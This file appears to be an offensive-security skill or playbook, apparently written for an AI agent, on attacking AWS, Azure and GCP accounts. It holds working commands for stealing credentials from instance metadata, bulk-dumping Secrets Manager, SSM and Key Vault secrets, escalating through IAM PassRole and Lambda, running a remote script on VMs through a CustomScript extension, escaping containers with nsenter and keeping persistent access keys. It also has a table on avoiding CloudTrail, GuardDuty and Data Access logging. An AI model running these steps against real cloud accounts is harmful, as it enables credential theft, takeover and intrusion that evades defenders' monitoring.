---
name: s3x-cloud-attack-paths
description: Cloud attack paths across AWS, Azure and GCP — quiet enumeration, IMDS and SSRF credential theft, IAM privesc chains, role assumption and OIDC trust abuse, CI/CD pivot, container and node escape, secret harvesting, key persistence, audit-log cost. Use when a credential, SSRF or foothold touches a cloud control plane. Skip on-prem-only scopes.
version: 1.0.0
author: Masriyan (sudo3rs)
license: MIT
tags: [aws, azure, gcp, iam, imds, oidc, container-escape, cloud, privesc]
---

# ☁️ Cloud Attack Paths

> In the cloud the network is a side effect of identity. Escalate the identity,
> not the subnet.

## When to use

- Any credential, SSRF, or foothold that touches a cloud account in scope.
- CI/CD pipelines and managed Kubernetes are in the same family.

## Preconditions

- A credential, SSRF, or host foothold that reaches a cloud account or identity.
- The account/subscription/project IDs and regions in scope.
- CLI access from the attack host (`aws`, `az`, `gcloud`) or raw HTTP.
- Permission to create objects (keys, users, extensions) if persistence is wanted.

## Phase 0 — Which cloud am I in?

```bash
curl -s -m 2 -H 'Metadata-Flavor: Google' http://169.254.169.254/computeMetadata/v1/ ; echo
curl -s -m 2 http://169.254.169.254/latest/meta-data/ ; echo
curl -s -m 2 -H 'Metadata: true' "http://169.254.169.254/metadata/instance?api-version=2021-02-01" | head -c 200
env | grep -Ei 'AWS_|AZURE_|GOOGLE_|ARM_|KUBE'
ls -la /var/run/secrets/kubernetes.io/serviceaccount/ 2>/dev/null
cat ~/.aws/credentials ~/.azure/azureProfile.json ~/.config/gcloud/application_default_credentials.json 2>/dev/null
```

The `169.254.169.254` metadata service is the cloud's front door: with SSRF you
are one request from credentials.

## AWS

### MDs v1 vs v2

v2 requires a token:

```bash
T=$(curl -s -X PUT http://169.254.169.254/latest/api/token \
     -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')
curl -s -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s -H "X-aws-ec2-metadata-token: $T" http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
```

### Enumerate what the identity can do

```bash
aws sts get-caller-identity
# the two authoritative calls, both cheap
aws iam list-attached-user-policies --user-name "$U"
aws iam get-account-authorization-details > authz.json     # one big call
# or offline review
python3 enumerate-iam.py --access-key "$AK" --secret-key "$SK"
```

### Known escalation chains (check each, then exploit)

| Chain | Requirement |
|-------|-------------|
| `iam:CreatePolicyVersion` + `SetAsDefault` | own policy |
| `iam:AttachUserPolicy`/`AttachRolePolicy` | self or a role you can assume |
| `iam:PassRole` + `ec2:RunInstances` | role with more rights |
| `iam:PassRole` + `lambda:CreateFunction`+`InvokeFunction` | same |
| `iam:PassRole` + `glue:CreateDevEndpoint` | same, no VPC |
| `lambda:UpdateFunctionCode` | existing function role |
| `ec2:AssociateIamInstanceProfile` | running instance |
| `sts:AssumeRole` chain | trust policy allows you |
| `sso:`/`iam identity center` misconfig | portal console access |
| `secretsmanager:GetSecretValue` | direct secret theft |

```bash
# PassRole -> Lambda total compromise
aws lambda create-function --function-name s3x --runtime python3.12 \
  --role arn:aws:iam::123456789012:role/TargetRole --handler i.h \
  --zip-file fileb://f.zip && aws lambda invoke --function-name s3x out.json
```

### Storage and secrets sweep

```bash
aws s3 ls
for b in $(aws s3 ls | awk '{print $3}'); do aws s3 ls "s3://$b" --no-sign-request 2>/dev/null | head -3; done
aws secretsmanager list-secrets --query 'SecretList[].Name' --output text | tr '\t' '\n' | xargs -I{} aws secretsmanager get-secret-value --secret-id {}
aws ssm get-parameters-by-path --path / --recursive --with-decryption --query 'Parameters[].Name'
```

### Persistence (AWS)

`iam:CreateAccessKey` on a role user, a second user with the same policy, a
`cron`-style EventBridge rule invoking a Lambda, or `ssm` association. Each is one
row in CloudTrail with a clear cleanup.

## Azure

```bash
az login --identity 2>/dev/null || az login --use-device-code
az account show; az ad signed-in-user show
az role assignment list --assignee "$OID" --all
# managed identity token, no CLI needed
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | jq -r .access_token
```

Paths: `Microsoft.ManagedIdentity/userAssignedIdentities/*/assign/action`,
`roleAssignments/write`, `automationAccounts/runbooks`, `virtualMachines/extensions/write`
(run a custom script extension), `keyVault/secrets/get`,
`storageAccounts/listKeys/action`, AAD app credential add (`az ad app credential reset`),
and consent/OAuth abuse (illicit consent grant, `offline_access`).

```bash
# key vault and storage are the data end of most chains
az keyvault secret list --vault-name "$KV" -o tsv --query '[].id' | xargs -I{} az keyvault secret show --id {}
az storage account keys list -n "$SA" --query '[0].value' -o tsv
# VM extension = RCE on the host
az vm extension set -n CustomScript --publisher Microsoft.Azure.Extensions \
  --vm-name "$VM" -g "$RG" --settings '{"fileUris":["https://h/x.sh"],"commandToExecute":"bash x.sh"}'
```

AAD: `AzureHound` for graph paths, `ROADtools` for the token/primary-refresh-token
chain. Conditional Access gaps (legacy auth, device-code flow) are the usual entry.

## GCP

```bash
curl -s -H 'Metadata-Flavor: Google' "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" | jq -r .access_token
gcloud auth list; gcloud projects list
gcloud projects get-iam-policy "$PROJ" --format=json > iam.json
```

Paths: `iam.serviceAccounts.actAs` + `compute.instances.create` (attach a more
privileged SA), `iam.serviceAccountKeys.create`, `cloudfunctions.deploy`,
`run.services.update`, `storage.objects.get`,
`secretmanager.versions.access`, and org-level `setIamPolicy`.

## CI/CD and OIDC trust

```bash
# is there a trust for a repo/branch you can influence?
aws iam list-roles --query "Roles[?AssumeRolePolicyDocument].{n:RoleName,p:AssumeRolePolicyDocument}"
```
Federation misconfigs (`repo:org/*` instead of a pinned branch, `sub` conditions
missing) let a PR or a fork assume a deploy role. Then read the pipeline env:
`GITHUB_TOKEN`, `ACTIONS_ID_TOKEN_REQUEST_*`, registry creds, and any `secrets.*`.

## Container and node escape

```bash
cat /proc/self/status | grep Cap; capsh --print | head -5
ls /var/run/docker.sock /run/containerd/containerd.sock 2>/dev/null
# privileged + hostPID
nsenter -t 1 -a --preserve-credentials
# mounted hostPath at /var/lib/kubelet -> add a static pod manifest
# k8s RBAC: can you patch pods / create daemonsets?
kubectl auth can-i --list
```
Escaping the pod is how a namespace-scoped finding becomes a node finding, and
the node's instance role is usually the real prize.

## Audit-log evasion (read the cost)

| Cloud | Log | Evasion |
|-------|-----|---------|
| AWS | CloudTrail | `--no-cli-pager` noise is normal; use read-only APIs; avoid `DeleteTrail` |
| AWS | GuardDuty | behaviour-based — spacing matters more than API choice |
| Azure | Activity Log + Entra sign-in | use existing sessions, avoid `roleAssignments/write` |
| GCP | Admin Activity / Data Access | Data Access is off by default — exploit that |

Never disable logging; document that you did not.

## Telemetry map

| Action | Signal |
|--------|--------|
| IMDS v1 request | instance-level, usually unlogged |
| `GetCallerIdentity` | CloudTrail, absolutely normal |
| `enumerate-iam` | hundreds of `AccessDenied` — very visible in GuardDuty |
| `CreateAccessKey` | CloudTrail + a real new key |
| `RunInstances` with `PassRole` | CloudTrail, clear |
| Extension/runbook execution | Activity Log, host-side process |
| Storage listing | Data Access logs if enabled |

## Failure modes

| Symptom | Cause | Fix |
|---------|-------|-----|
| IMDS 401 | v2 required | fetch the token first |
| IMDS unreachable in container | hop limit 1 | use the pod's projected token, or `hostNetwork` |
| `enumerate-iam` too noisy | hundreds of denies | prefer `authz.json` offline review |
| GuardDuty alert after enumeration | volume | slow down, use the console-less path |
| `az login` blocked | CA policy | device code, or the managed identity |

## Checklist

- [ ] Cloud(s) and identity established before any API call
- [ ] Capabilities enumerated cheaply (authz dump / `can-i --list`)
- [ ] Escalation chain chosen, `PassRole`/`actAs` requirements verified
- [ ] Storage/secret sweep bounded to in-scope accounts
- [ ] CI/CD trust and OIDC conditions reviewed
- [ ] Persistence key/token logged with expiry
- [ ] Audit-log cost of each step recorded
- [ ] Region and account IDs in the evidence

## Handoff

→ `s3x-linux-post-exploitation` / `s3x-windows-stealth-tradecraft` (host from the
cloud), `s3x-ad-persistence-tier0` (hybrid identity), `s3x-covert-exfil`,
`s3x-report-deliverable`.
